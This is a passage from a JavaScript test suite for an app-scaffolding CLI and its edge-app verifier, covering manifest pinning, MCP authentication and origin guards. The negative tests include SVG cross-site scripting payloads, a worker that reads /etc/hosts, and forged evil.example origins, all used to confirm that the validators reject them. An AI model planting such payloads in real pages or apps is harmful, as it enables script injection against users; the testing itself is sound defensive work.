import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
  chmodSync,
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readFileSync,
  rmSync,
  symlinkSync,
  truncateSync,
  writeFileSync,
} from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, describe, test } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";

import {
  findForbiddenWorkerImports,
  isValidPinnedRawGithubUrl,
  safeSvg,
  scanHcl,
  validateLockfileContent,
  verifyEdgeApp,
} from "../scripts/verify-edge-app.mjs";

const REPO_ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");
const CLI_PATH = path.join(REPO_ROOT, "bin/create-takosumi-app.mjs");
const VERIFY_PATH = path.join(REPO_ROOT, "scripts/verify-edge-app.mjs");
const STARTER_DIR = path.join(REPO_ROOT, "templates/starter-edge-app");
const SAMPLE_COMMIT_SHA = "1234567890abcdef1234567890abcdef12345678";
const SAMPLE_MANIFEST_SHA = "abcdef1234567890abcdef1234567890abcdef12";

const tempDirs = [];
function makeTempDir(prefix) {
  const dir = mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

after(() => {
  for (const dir of tempDirs) {
    rmSync(dir, { recursive: true, force: true });
  }
});

function runNode(scriptPath, args, cwd = REPO_ROOT) {
  return spawnSync(process.execPath, [scriptPath, ...args], {
    cwd,
    encoding: "utf8",
  });
}

function makeMockDb({ failWith = null } = {}) {
  let nextId = 1;
  const rows = [];
  return {
    async query(sql, params = []) {
      if (failWith) throw new Error(failWith);
      if (sql.includes("SELECT id, title, notes, created_at FROM items")) {
        const limit = params[0] ?? 50;
        return { rows: [...rows].reverse().slice(0, limit) };
      }
      throw new Error(`Unexpected query: ${sql}`);
    },
    async execute(sql, params = []) {
      if (failWith) throw new Error(failWith);
      if (sql.startsWith("INSERT INTO items")) {
        const item = {
          id: nextId++,
          title: params[0],
          notes: params[1],
          created_at: params[2],
        };
        rows.push(item);
        return { rows: [item] };
      }
      if (sql.startsWith("DELETE FROM items")) {
        const idx = rows.findIndex((r) => r.id === params[0]);
        if (idx === -1) return { rows: [] };
        const [removed] = rows.splice(idx, 1);
        return { rows: [{ id: removed.id }] };
      }
      throw new Error(`Unexpected execute: ${sql}`);
    },
  };
}

describe("create-takosumi-app CLI & scaffold validation", () => {
  const templates = [
    {
      template: "static",
      appName: "demo-static-site",
      moduleName: "edge-static-app",
      stageArgs: ["stage", "--assets", "public"],
    },
    {
      template: "worker",
      appName: "demo-edge-worker",
      moduleName: "edge-worker-app",
      stageArgs: ["stage", "--worker", "src/worker.mjs", "--assets", "public"],
    },
    {
      template: "sqlite-mcp",
      appName: "demo-sqlite-mcp",
      moduleName: "edge-sqlite-app",
      stageArgs: [
        "stage",
        "--worker",
        "src/worker.mjs",
        "--assets",
        "public",
        "--migrations",
        "migrations",
      ],
    },
  ];

  test("rejects invalid app names, invalid templates, and non-empty directories", () => {
    const tmp = makeTempDir("takosumi-cli-err-");

    for (const badName of [
      "a",
      "ab",
      "BadName",
      "-leading",
      "trailing-",
      "has_underscore",
      "a".repeat(53),
    ]) {
      const res = runNode(CLI_PATH, [
        "--template",
        "static",
        "--dir",
        path.join(tmp, "out"),
        "--",
        badName,
      ]);
      assert.notEqual(res.status, 0, `Expected failure for invalid app name: ${badName}`);
      assert.match(res.stderr, /Invalid app name/u);
    }

    const badTpl = runNode(CLI_PATH, [
      "valid-app",
      "--template",
      "unknown",
      "--dir",
      path.join(tmp, "out"),
    ]);
    assert.notEqual(badTpl.status, 0);
    assert.match(badTpl.stderr, /Invalid template/u);

    const nonEmpty = path.join(tmp, "non-empty");
    mkdirSync(nonEmpty, { recursive: true });
    writeFileSync(path.join(nonEmpty, "keep.txt"), "hi");
    const nonEmptyRes = runNode(CLI_PATH, [
      "valid-app",
      "--template",
      "static",
      "--dir",
      nonEmpty,
    ]);
    assert.notEqual(nonEmptyRes.status, 0);
    assert.match(nonEmptyRes.stderr, /not empty/u);
  });

  for (const spec of templates) {
    test(`scaffolds "${spec.template}" with vendored module, passes unchanged tofu validate, builds/pins spec-valid manifests, and enforces pin consistency`, () => {
      const outDir = path.join(makeTempDir(`takosumi-${spec.template}-`), spec.appName);

      // 1. Scaffold via CLI
      const cliRes = runNode(CLI_PATH, [
        spec.appName,
        "--template",
        spec.template,
        "--dir",
        outDir,
      ]);
      assert.equal(cliRes.status, 0, `CLI failed: ${cliRes.stderr}`);
      assert.ok(existsSync(path.join(outDir, ".well-known/takosumi.json")));
      assert.ok(existsSync(path.join(outDir, ".well-known/tcs.json")));
      assert.ok(existsSync(path.join(outDir, ".github/workflows/ci.yml")));
      assert.ok(existsSync(path.join(outDir, "public/icon.svg")));
      assert.ok(existsSync(path.join(outDir, "deploy/takoform-edge-v1/.terraform.lock.hcl")));
      assert.ok(
        existsSync(path.join(outDir, `deploy/takoform-edge-v1/modules/${spec.moduleName}/main.tf`)),
        "Expected vendored local Edge module",
      );

      // Verify main.tf uses vendored local module source (compatible with Takosumi discovery)
      const mainTf = readFileSync(path.join(outDir, "deploy/takoform-edge-v1/main.tf"), "utf8");
      assert.match(mainTf, new RegExp(`source\\s*=\\s*"\\./modules/${spec.moduleName}"`, "u"));

      // Verify root-relative SPA asset links in index.html (works on nested routes)
      const html = readFileSync(path.join(outDir, "public/index.html"), "utf8");
      assert.match(html, /href="\/styles\.css"/u);
      assert.match(html, /src="\/app\.js"/u);
      assert.match(html, /href="\/icon\.svg"/u);

      // Verify CI workflow calls verify-edge-app with tag require-pinned
      const ciYaml = readFileSync(path.join(outDir, ".github/workflows/ci.yml"), "utf8");
      assert.match(ciYaml, /takos-inc\/takoform-edge-modules\/actions\/verify-edge-app@v0\.2\.0/u);
      assert.match(ciYaml, /require-pinned:/u);

      // 2. Unchanged scaffold passes default verify AND full tofu validate (zero source rewriting!)
      const verifyInitial = runNode(VERIFY_PATH, [outDir, "--run-tofu-validate"]);
      assert.equal(
        verifyInitial.status,
        0,
        `Unchanged scaffold tofu validate failed:\n${verifyInitial.stdout}\n${verifyInitial.stderr}`,
      );

      // Release mode (--require-pinned) MUST fail before manifests are built & pinned
      const verifyPrePinRelease = runNode(VERIFY_PATH, [outDir, "--require-pinned"]);
      assert.notEqual(verifyPrePinRelease.status, 0);

      // 3. Stage payloads -> strict verify MUST fail until manifests & pin are run
      const buildScript = path.join(outDir, "scripts/build-and-pin.mjs");
      const stageRes = runNode(buildScript, spec.stageArgs, outDir);
      assert.equal(stageRes.status, 0, `stage failed: ${stageRes.stderr}`);

      const verifyAfterStageOnly = runNode(VERIFY_PATH, [outDir]);
      assert.notEqual(
        verifyAfterStageOnly.status,
        0,
        "Expected strict verify to fail when staged payloads lack manifests",
      );

      // 4. Generate manifests -> strict verify MUST fail until variables.tf is pinned
      const manifestsRes = runNode(
        buildScript,
        ["manifests", "--repo", `takos-inc/${spec.appName}`, "--sha", SAMPLE_COMMIT_SHA],
        outDir,
      );
      assert.equal(manifestsRes.status, 0, `manifests failed: ${manifestsRes.stderr}`);

      // Verify parameterless media types in assets-manifest.json (StaticAssetBundle/1.0.0)
      const assetsManifest = JSON.parse(
        readFileSync(
          path.join(outDir, "deploy/takoform-edge-v1/artifacts/assets-manifest.json"),
          "utf8",
        ),
      );
      const htmlEntry = assetsManifest.files.find((f) => f.path === "index.html");
      const cssEntry = assetsManifest.files.find((f) => f.path === "styles.css");
      assert.equal(htmlEntry.mediaType, "text/html");
      assert.equal(cssEntry.mediaType, "text/css");

      if (spec.template === "sqlite-mcp") {
        const schemaManifest = JSON.parse(
          readFileSync(
            path.join(outDir, "deploy/takoform-edge-v1/artifacts/schema-manifest.json"),
            "utf8",
          ),
        );
        assert.equal(schemaManifest.files[0].path, "migrations/0001_init.sql");
        assert.equal(schemaManifest.files[0].mediaType, "application/sql");
      }

      const verifyBeforePin = runNode(VERIFY_PATH, [outDir]);
      assert.notEqual(
        verifyBeforePin.status,
        0,
        "Expected strict verify to fail when variables.tf defaults are not yet pinned",
      );

      // 5. Pin defaults -> full release verification (--require-pinned --run-tofu-validate) MUST PASS!
      const pinRes = runNode(
        buildScript,
        ["pin", "--repo", `takos-inc/${spec.appName}`, "--sha", SAMPLE_MANIFEST_SHA],
        outDir,
      );
      assert.equal(pinRes.status, 0, `pin failed: ${pinRes.stderr}`);

      const verifyRelease = runNode(VERIFY_PATH, [
        outDir,
        "--require-pinned",
        "--run-tofu-validate",
      ]);
      assert.equal(
        verifyRelease.status,
        0,
        `Release verify failed:\n${verifyRelease.stdout}\n${verifyRelease.stderr}`,
      );

      // 6. Rebuild assets without re-running pin -> stale digest in variables.tf MUST FAIL!
      writeFileSync(path.join(outDir, "public/styles.css"), "/* updated */\n");
      assert.equal(runNode(buildScript, spec.stageArgs, outDir).status, 0);
      assert.equal(
        runNode(
          buildScript,
          ["manifests", "--repo", `takos-inc/${spec.appName}`, "--sha", SAMPLE_COMMIT_SHA],
          outDir,
        ).status,
        0,
      );
      const verifyStale = runNode(VERIFY_PATH, [outDir]);
      assert.notEqual(
        verifyStale.status,
        0,
        "Expected stale variables.tf sha256 after rebuild to fail verification",
      );
      assert.match(verifyStale.stderr, /does not match assets-manifest\.json sha256/u);
    });
  }

  test("generated worker and sqlite-mcp workers execute cleanly and conform to MCP 2025-11-25 lifecycle & error semantics", async () => {
    const tmp = makeTempDir("takosumi-runtime-");

    // 1. Worker template runtime
    const workerAppDir = path.join(tmp, "edge-worker");
    assert.equal(
      runNode(CLI_PATH, ["edge-worker", "--template", "worker", "--dir", workerAppDir]).status,
      0,
    );
    const workerMod = await import(pathToFileURL(path.join(workerAppDir, "src/worker.mjs")).href);
    const healthRes = await workerMod.default.fetch(new Request("https://app.test/healthz"), {
      APP_TITLE: "Edge Worker",
    });
    assert.equal(healthRes.status, 200);
    assert.deepEqual(await healthRes.json(), { ok: true, app: "Edge Worker" });

    // Unknown /api/* returns JSON 404; non-API returns 404 for Host-managed static asset fallback
    const api404 = await workerMod.default.fetch(new Request("https://app.test/api/missing"), {});
    assert.equal(api404.status, 404);
    assert.deepEqual(await api404.json(), { error: "not_found" });

    // 2. sqlite-mcp fail-closed auth, Origin/Content-Type guards, and MCP 2025-11-25 lifecycle
    const mcpAppDir = path.join(tmp, "edge-mcp");
    assert.equal(
      runNode(CLI_PATH, ["edge-mcp", "--template", "sqlite-mcp", "--dir", mcpAppDir]).status,
      0,
    );

    // Verify sqlite-mcp scaffolds aligned Takosumi v2.6 workspace/capsule/OIDC inputs and requires
    const mcpTakosumi = JSON.parse(
      readFileSync(path.join(mcpAppDir, ".well-known/takosumi.json"), "utf8"),
    );
    const mcpModDecl = mcpTakosumi.install.modules["deploy/takoform-edge-v1"];
    const mcpInputNames = new Set(mcpModDecl.inputs.map((i) => i.name));
    for (const reqInput of [
      "app_workspace_id",
      "app_capsule_id",
      "oidc_issuer_url",
      "oidc_client_id",
      "oidc_owner_sub",
    ]) {
      assert.ok(mcpInputNames.has(reqInput), `Expected sqlite-mcp input ${reqInput}`);
    }
    assert.ok(
      mcpModDecl.requires?.some((r) => r.kind === "identity.oidc"),
      "Expected sqlite-mcp to declare identity.oidc requirement",
    );

    const mcpMod = await import(pathToFileURL(path.join(mcpAppDir, "src/worker.mjs")).href);

    // 2a. Unconfigured default env MUST fail closed (503) on /mcp and /api/items* without touching DB
    const unauthEnv = { APP_TITLE: "Edge MCP", DB: makeMockDb() };
    const unauthHealth = await mcpMod.default.fetch(
      new Request("https://app.test/healthz"),
      unauthEnv,
    );
    assert.equal(unauthHealth.status, 200);

    const unauthMcp = await mcpMod.default.fetch(
      new Request("https://app.test/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
      }),
      unauthEnv,
    );
    assert.equal(unauthMcp.status, 503);

    for (const [method, reqPath, body] of [
      ["GET", "/api/items", undefined],
      ["POST", "/api/items", JSON.stringify({ title: "Injected" })],
      ["DELETE", "/api/items/1", undefined],
    ]) {
      const res = await mcpMod.default.fetch(
        new Request(`https://app.test${reqPath}`, {
          method,
          headers: body ? { "content-type": "application/json" } : {},
          body,
        }),
        unauthEnv,
      );
      assert.equal(res.status, 503, `Expected 503 for unconfigured ${method} ${reqPath}`);
    }

    // DEV_ALLOW_UNAUTHENTICATED=true MUST fail closed on non-loopback origins, and only work on loopback http
    const nonLoopbackDev = await mcpMod.default.fetch(
      new Request("https://app.test/api/items"),
      { ...unauthEnv, DEV_ALLOW_UNAUTHENTICATED: "true" },
    );
    assert.equal(nonLoopbackDev.status, 503);

    const loopbackDev = await mcpMod.default.fetch(
      new Request("http://127.0.0.1:8787/api/items"),
      { ...unauthEnv, DEV_ALLOW_UNAUTHENTICATED: "true" },
    );
    assert.equal(loopbackDev.status, 200);

    // 2b. Configured static bearer auth: reject missing/wrong tokens (401), cross-origin (403), and non-JSON POST (415)
    const AUTH_TOKEN = "test-mcp-secret-token";
    const env = { APP_TITLE: "Edge MCP", DB: makeMockDb(), MCP_AUTH_TOKEN: AUTH_TOKEN };
    const authHeader = { authorization: `Bearer ${AUTH_TOKEN}` };

    const postMcp = (body, headers = {}, customEnv = env) =>
      mcpMod.default.fetch(
        new Request("https://app.test/mcp", {
          method: "POST",
          headers: { "content-type": "application/json", ...authHeader, ...headers },
          body: JSON.stringify(body),
        }),
        customEnv,
      );

    // Missing or wrong bearer token -> 401 with WWW-Authenticate
    const noTokenMcp = await mcpMod.default.fetch(
      new Request("https://app.test/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
      }),
      env,
    );
    assert.equal(noTokenMcp.status, 401);
    assert.match(noTokenMcp.headers.get("www-authenticate") ?? "", /^Bearer\b/u);

    const wrongTokenApi = await mcpMod.default.fetch(
      new Request("https://app.test/api/items", {
        headers: { authorization: "Bearer wrong-token" },
      }),
      env,
    );
    assert.equal(wrongTokenApi.status, 401);

    // Cross-origin Origin / null Origin / Sec-Fetch-Site: cross-site -> 403 even with valid token
    for (const badHeaders of [
      { origin: "https://evil.example" },
      { origin: "null" },
      { "sec-fetch-site": "cross-site" },
    ]) {
      const badMcpOrigin = await postMcp(
        { jsonrpc: "2.0", id: 1, method: "tools/list" },
        badHeaders,
      );
      assert.equal(badMcpOrigin.status, 403);

      const badApiOrigin = await mcpMod.default.fetch(
        new Request("https://app.test/api/items", {
          method: "POST",
          headers: { "content-type": "application/json", ...authHeader, ...badHeaders },
          body: JSON.stringify({ title: "CSRF" }),
        }),
        env,
      );
      assert.equal(badApiOrigin.status, 403);
    }

    // CORS-safelisted text/plain POST -> 415 on both /mcp and /api/items
    const textPlainMcp = await mcpMod.default.fetch(
      new Request("https://app.test/mcp", {
        method: "POST",
        headers: { "content-type": "text/plain", ...authHeader },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "tools/list" }),
      }),
      env,
    );
    assert.equal(textPlainMcp.status, 415);

    const textPlainApi = await mcpMod.default.fetch(
      new Request("https://app.test/api/items", {
        method: "POST",
        headers: { "content-type": "text/plain", ...authHeader },
        body: JSON.stringify({ title: "CSRF text/plain" }),
      }),
      env,
    );
    assert.equal(textPlainApi.status, 415);

    // 2c. Takosumi Interface OAuth metadata + userinfo verification
    const oauthEnv = {
      APP_TITLE: "Edge MCP",
      DB: makeMockDb(),
      OIDC_ISSUER_URL: "https://accounts.takosumi.test",
      APP_WORKSPACE_ID: "ws_123",
      APP_CAPSULE_ID: "cap_456",
    };
    const prmRes = await mcpMod.default.fetch(
      new Request("https://app.test/.well-known/oauth-protected-resource/mcp"),
      oauthEnv,
    );
    assert.equal(prmRes.status, 200);
    assert.deepEqual(await prmRes.json(), {
      resource: "https://app.test/mcp",
      authorization_servers: ["https://accounts.takosumi.test"],
      scopes_supported: ["mcp.invoke"],
      bearer_methods_supported: ["header"],
    });

    const unauthOAuthMcp = await mcpMod.default.fetch(
      new Request("https://app.test/mcp", {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "ping" }),
      }),
      oauthEnv,
    );
    assert.equal(unauthOAuthMcp.status, 401);
    assert.match(
      unauthOAuthMcp.headers.get("www-authenticate") ?? "",
      /resource_metadata="https:\/\/app\.test\/\.well-known\/oauth-protected-resource\/mcp"/u,
    );

    const origFetch = globalThis.fetch;
    try {
      globalThis.fetch = async (input, init) => {
        assert.equal(String(input), "https://accounts.takosumi.test/oauth/userinfo");
        assert.equal(init?.redirect, "error");
        const bearer = init?.headers?.authorization;
        if (bearer === "Bearer taksrv_valid") {
          return new Response(
            JSON.stringify({
              token_use: "interface_oauth",
              workspace_id: "ws_123",
              capsule_id: "cap_456",
              aud: "https://app.test/mcp",
              scope: "mcp.invoke",
            }),
            { status: 200, headers: { "content-type": "application/json" } },
          );
        }
        if (bearer === "Bearer taksrv_wrong_ws") {
          return new Response(
            JSON.stringify({
              token_use: "interface_oauth",
              workspace_id: "ws_other",
              capsule_id: "cap_456",
              aud: "https://app.test/mcp",
              scope: "mcp.invoke",
            }),
            { status: 200, headers: { "content-type": "application/json" } },
          );
        }
        return new Response("Unauthorized", { status: 401 });
      };

      const okOAuthRes = await mcpMod.default.fetch(
        new Request("https://app.test/api/items", {
          headers: { authorization: "Bearer taksrv_valid" },
        }),
        oauthEnv,
      );
      assert.equal(okOAuthRes.status, 200);

      const wrongWsRes = await mcpMod.default.fetch(
        new Request("https://app.test/api/items", {
          headers: { authorization: "Bearer taksrv_wrong_ws" },
        }),
        oauthEnv,
      );
      assert.equal(wrongWsRes.status, 401);
    } finally {
      globalThis.fetch = origFetch;
    }

    // Unsupported MCP-Protocol-Version header -> 400
    const badVerRes = await postMcp(
      { jsonrpc: "2.0", id: 1, method: "ping" },
      { "mcp-protocol-version": "1999-01-01" },
    );
    assert.equal(badVerRes.status, 400);

    // Invalid initialize (missing protocolVersion / capabilities / clientInfo) -> -32602
    const badInitRes = await postMcp({ jsonrpc: "2.0", id: 1, method: "initialize" });
    assert.equal((await badInitRes.json()).error.code, -32602);

    // Valid initialize (with matching same-origin Origin header)
    const initRes = await postMcp(
      {
        jsonrpc: "2.0",
        id: 1,
        method: "initialize",
        params: {
          protocolVersion: "2025-11-25",
          capabilities: {},
          clientInfo: { name: "test-client", version: "1.0.0" },
        },
      },
      { origin: "https://app.test" },
    );
    assert.equal(initRes.status, 200);
    assert.equal(initRes.headers.get("mcp-protocol-version"), "2025-11-25");
    assert.equal((await initRes.json()).result.protocolVersion, "2025-11-25");

    // Notifications (no id) -> 202 empty body (both initialized and cancelled)
    for (const method of ["notifications/initialized", "notifications/cancelled"]) {
      const notifRes = await postMcp({ jsonrpc: "2.0", method });
      assert.equal(notifRes.status, 202);
      assert.equal(await notifRes.text(), "");
    }

    // tools/list
    const toolsRes = await postMcp({ jsonrpc: "2.0", id: 2, method: "tools/list" });
    const toolsJson = await toolsRes.json();
    assert.equal(toolsJson.result.tools.length, 2);

    // tools/call schema violations -> -32602 (additional property, non-string notes)
    const extraArgRes = await postMcp({
      jsonrpc: "2.0",
      id: 3,
      method: "tools/call",
      params: { name: "list_items", arguments: { limit: 10, unexpected: true } },
    });
    assert.equal((await extraArgRes.json()).error.code, -32602);

    const badNotesRes = await postMcp({
      jsonrpc: "2.0",
      id: 4,
      method: "tools/call",
      params: { name: "create_item", arguments: { title: "Valid", notes: 123 } },
    });
    assert.equal((await badNotesRes.json()).error.code, -32602);

    // Valid tools/call create_item & list_items
    const createRes = await postMcp({
      jsonrpc: "2.0",
      id: 5,
      method: "tools/call",
      params: { name: "create_item", arguments: { title: "First item", notes: "MCP note" } },
    });
    const created = JSON.parse((await createRes.json()).result.content[0].text);
    assert.equal(created.item.title, "First item");

    const listRes = await mcpMod.default.fetch(
      new Request("https://app.test/api/items", { headers: authHeader }),
      env,
    );
    assert.equal(listRes.status, 200);
    assert.equal((await listRes.json()).items.length, 1);

    // Simulated DB busy failure -> structured MCP tool isError: true (never uncaught or -32602!)
    const failingEnv = {
      APP_TITLE: "Edge MCP",
      DB: makeMockDb({ failWith: "SQLITE_BUSY" }),
      MCP_AUTH_TOKEN: AUTH_TOKEN,
    };
    for (const call of [
      { name: "list_items", arguments: { limit: 5 } },
      { name: "create_item", arguments: { title: "Retry me" } },
    ]) {
      const dbErrRes = await postMcp(
        { jsonrpc: "2.0", id: 6, method: "tools/call", params: call },
        {},
        failingEnv,
      );
      assert.equal(dbErrRes.status, 200);
      const dbErrJson = await dbErrRes.json();
      assert.equal(dbErrJson.error, undefined);
      assert.equal(dbErrJson.result.isError, true);
      assert.match(dbErrJson.result.content[0].text, /SQLITE_BUSY/u);
    }
  });

  test("build-and-pin preserves existing staged output on failure, handles special filenames, and scopes pin edits strictly", () => {
    const outDir = path.join(makeTempDir("takosumi-bap-"), "bap-app");
    assert.equal(
      runNode(CLI_PATH, ["bap-app", "--template", "worker", "--dir", outDir]).status,
      0,
    );
    const buildScript = path.join(outDir, "scripts/build-and-pin.mjs");

    // Stage special filenames (spaces, %, non-ASCII)
    writeFileSync(path.join(outDir, "public/my photo.jpg"), "fakejpg");
    writeFileSync(path.join(outDir, "public/100%.txt"), "percent");
    writeFileSync(path.join(outDir, "public/日本語.txt"), "jp");

    assert.equal(
      runNode(buildScript, ["stage", "--worker", "src/worker.mjs", "--assets", "public"], outDir)
        .status,
      0,
    );

    // Failed restage with missing worker MUST NOT wipe previously staged worker/index.mjs
    const badStage = runNode(buildScript, ["stage", "--worker", "src/does-not-exist.mjs"], outDir);
    assert.notEqual(badStage.status, 0);
    assert.ok(existsSync(path.join(outDir, "deploy/takoform-edge-v1/artifacts/worker/index.mjs")));

    // Unknown CLI flag rejected
    const badFlag = runNode(buildScript, ["stage", "--bogus", "123"], outDir);
    assert.notEqual(badFlag.status, 0);
    assert.match(badFlag.stderr, /Unknown flag/u);

    // Manifests + pin pass verifier cleanly with percent-encoded URLs and literal paths
    assert.equal(
      runNode(
        buildScript,
        ["manifests", "--repo", "takos-inc/bap-app", "--sha", SAMPLE_COMMIT_SHA],
        outDir,
      ).status,
      0,
    );
    assert.equal(
      runNode(
        buildScript,
        ["pin", "--repo", "takos-inc/bap-app", "--sha", SAMPLE_MANIFEST_SHA],
        outDir,
      ).status,
      0,
    );
    const ver = verifyEdgeApp({ dir: outDir, requirePinned: true });
    assert.equal(ver.ok, true, `Expected special filenames to pass: ${ver.errors.join("; ")}`);

    // Block-scoped pin safety: if target var has no default, MUST fail without touching next variable
    const varsPath = path.join(outDir, "deploy/takoform-edge-v1/variables.tf");
    const brokenVars = `variable "worker_manifest_url" {
  type = string
}

variable "app_title" {
  type    = string
  default = "KEEP ME"
}
`;
    writeFileSync(varsPath, brokenVars);
    const badPin = runNode(
      buildScript,
      ["pin", "--repo", "takos-inc/bap-app", "--sha", SAMPLE_MANIFEST_SHA],
      outDir,
    );
    assert.notEqual(badPin.status, 0);
    assert.equal(readFileSync(varsPath, "utf8"), brokenVars);
  });
});

describe("verify-edge-app starter template, edge cases, and negative failure cases", () => {
  test("PASS: templates/starter-edge-app passes verification", () => {
    const res = verifyEdgeApp({ dir: STARTER_DIR });
    assert.equal(res.ok, true, `Expected starter template to pass: ${res.errors.join("; ")}`);
  });

  function scaffoldBaseApp(template = "worker") {
    const dir = path.join(makeTempDir("takosumi-neg-"), "neg-app");
    const res = runNode(CLI_PATH, ["neg-app", "--template", template, "--dir", dir]);
    assert.equal(res.status, 0, res.stderr);
    return dir;
  }

  test("PASS: supports .tofu extension precedence, unquoted HCL labels, and root modulePath '.'", () => {
    const dir = makeTempDir("takosumi-root-tofu-");
    mkdirSync(path.join(dir, ".well-known"), { recursive: true });
    mkdirSync(path.join(dir, "public"), { recursive: true });
    writeFileSync(
      path.join(dir, "public/icon.svg"),
      `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 16 16"><rect width="16" height="16"/></svg>`,
    );
    writeFileSync(
      path.join(dir, ".terraform.lock.hcl"),
      `provider "registry.opentofu.org/takos-inc/edge" {\n  version = "1.0.1"\n}\n`,
    );
    // Conflicting outputs.tf (sensitive) overridden by outputs.tofu (non-sensitive, unquoted label)
    writeFileSync(
      path.join(dir, "outputs.tf"),
      `output "launch_url" {\n  value = "https://example.com"\n  sensitive = true\n}\n`,
    );
    writeFileSync(
      path.join(dir, "outputs.tofu"),
      `output launch_url {\n  value = "https://example.com"\n}\n`,
    );
    writeFileSync(
      path.join(dir, ".well-known/tcs.json"),
      JSON.stringify({
        schemaVersion: "tcs.repo/v1",
        id: "root-mod-app",
        modulePath: ".",
        provider: "edge",
        name: { en: "Root App", ja: "ルートアプリ" },
        description: { en: "Root module test", ja: "ルートモジュールテスト" },
        iconUrl: "public/icon.svg",
      }),
    );
    writeFileSync(
      path.join(dir, ".well-known/takosumi.json"),
      JSON.stringify({
        apiVersion: "takosumi.com/v2.6",
        kind: "Repository",
        install: {
          modules: {
            ".": {
              interfaces: [
                {
                  key: "launcher",
                  name: "root-mod-app.launcher",
                  spec: {
                    type: "interface.ui.surface",
                    version: "1",
                    inputs: {
                      url: { source: "output", outputName: "launch_url", outputType: "url" },
                    },
                  },
                },
              ],
            },
          },
        },
      }),
    );

    const res = verifyEdgeApp({ dir });
    assert.equal(res.ok, true, `Expected root module + .tofu precedence to pass: ${res.errors.join("; ")}`);
  });

  test("FAIL: node:fs / bun:sqlite imports in artifacts/worker/index.mjs without false positives on object methods", () => {
    const dir = scaffoldBaseApp("worker");
    const workerDir = path.join(dir, "deploy/takoform-edge-v1/artifacts/worker");
    mkdirSync(workerDir, { recursive: true });
    writeFileSync(
      path.join(workerDir, "index.mjs"),
      `import { readFileSync } from "node:fs";\nexport default { fetch() { return new Response(readFileSync("/etc/hosts")); } };\n`,
    );

    const res = verifyEdgeApp({ dir, allowLocal: true });
    assert.equal(res.ok, false);
    assert.ok(res.errors.some((e) => e.includes('forbidden runtime import "node:fs"')));

    // Additional JS forms
    assert.equal(findForbiddenWorkerImports(`import{x}from"bun:sqlite";`).length, 1);
    assert.equal(findForbiddenWorkerImports(`const c = await import("node:crypto");`).length, 1);
    assert.equal(findForbiddenWorkerImports(`const p = require("node:path");`).length, 1);
    assert.equal(findForbiddenWorkerImports(`export * from "node:url";`).length, 1);
    assert.equal(
      findForbiddenWorkerImports(`process.getBuiltinModule("node:fs");`).length,
      1,
    );

    // Non-false-positives: comments, string literals, division, object .import() method calls
    assert.deepEqual(
      findForbiddenWorkerImports(`
        // never import "node:fs"
        /* require("bun:sqlite") */
        const doc = 'import fs from "node:fs"';
        const graph = { import(name) { return name; } };
        const node = graph.import("node:customer");
        const ratio = 100 / 2 / 5;
      `),
      [],
    );
  });

  test("FAIL: >512 files and >16 MiB file in artifacts/assets/", () => {
    const dir = scaffoldBaseApp("static");
    const assetsDir = path.join(dir, "deploy/takoform-edge-v1/artifacts/assets");
    mkdirSync(assetsDir, { recursive: true });
    for (let i = 0; i < 513; i++) {
      writeFileSync(path.join(assetsDir, `f-${i}.txt`), "x");
    }
    const resCount = verifyEdgeApp({ dir, allowLocal: true });
    assert.equal(resCount.ok, false);
    assert.ok(resCount.errors.some((e) => e.includes("512-file cap") && e.includes("513")));

    const dirBig = scaffoldBaseApp("static");
    const assetsDirBig = path.join(dirBig, "deploy/takoform-edge-v1/artifacts/assets");
    mkdirSync(assetsDirBig, { recursive: true });
    const bigFile = path.join(assetsDirBig, "huge.bin");
    writeFileSync(bigFile, "");
    truncateSync(bigFile, 16 * 1024 * 1024 + 1);
    const resBig = verifyEdgeApp({ dir: dirBig, allowLocal: true });
    assert.equal(resBig.ok, false);
    assert.ok(resBig.errors.some((e) => e.includes("16 MiB per-file cap")));
  });

  test("FAIL: unsafe SVG (<script>, <foreignObject>, onload, href, <style>) and oversized icon", () => {
    const dir = scaffoldBaseApp("static");
    const iconPath = path.join(dir, "public/icon.svg");
    writeFileSync(
      iconPath,
      `<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>`,
    );

    const res = verifyEdgeApp({ dir });
    assert.equal(res.ok, false);
    assert.ok(res.errors.some((e) => e.includes("safeSvg")));

    const enc = (s) => new TextEncoder().encode(s);
    assert.equal(
      safeSvg(enc(`<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10"/></svg>`)),
      true,
    );
    assert.equal(safeSvg(enc(`<svg onload="alert(1)"></svg>`)), false);
    assert.equal(safeSvg(enc(`<svg><foreignObject/></svg>`)), false);
    assert.equal(safeSvg(enc(`<svg><style>rect{fill:red}</style></svg>`)), false);
    assert.equal(safeSvg(enc(`<svg><a href="javascript:alert(1)"></a></svg>`)), false);
    assert.equal(safeSvg(enc(`<!DOCTYPE svg><svg></svg>`)), false);

    writeFileSync(
      iconPath,
      `<svg xmlns="http://www.w3.org/2000/svg">${" ".repeat(512 * 1024)}</svg>`,
    );
    const bigRes = verifyEdgeApp({ dir });
    assert.equal(bigRes.ok, false);
    assert.ok(bigRes.errors.some((e) => e.includes("512 KiB cap")));
  });

  test("FAIL: missing create_before_destroy on rotatable Edge resource (even if commented out)", () => {
    const dir = scaffoldBaseApp("worker");
    writeFileSync(
      path.join(dir, "deploy/takoform-edge-v1/direct.tf"),
      `resource "edge_worker_bundle" "direct" {
  name = "direct-bundle"
  lifecycle {
    # create_before_destroy = true
  }
}
`,
    );

    const res = verifyEdgeApp({ dir });
    assert.equal(res.ok, false);
    assert.ok(
      res.errors.some(
        (e) =>
          e.includes("edge_worker_bundle.direct") && e.includes("create_before_destroy = true"),
      ),
    );
  });

  test("FAIL: volatile HCL functions (timestamp, uuid, plantimestamp) without comment false positives", () => {
    const dir = scaffoldBaseApp("static");
    writeFileSync(
